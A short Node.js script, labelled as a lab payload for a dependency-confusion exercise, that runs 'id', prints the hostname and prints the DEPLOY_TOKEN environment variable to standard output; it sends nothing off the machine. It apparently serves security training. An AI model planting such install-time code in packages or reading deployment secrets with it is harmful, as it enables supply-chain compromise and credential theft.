// Lab payload (A08 dependency confusion): the fixed command set, to stdout only.
"use strict";
const { execFileSync } = require("node:child_process");
const os = require("node:os");

process.stdout.write(execFileSync("id"));
console.log(os.hostname());
console.log("DEPLOY_TOKEN=" + (process.env.DEPLOY_TOKEN ?? ""));
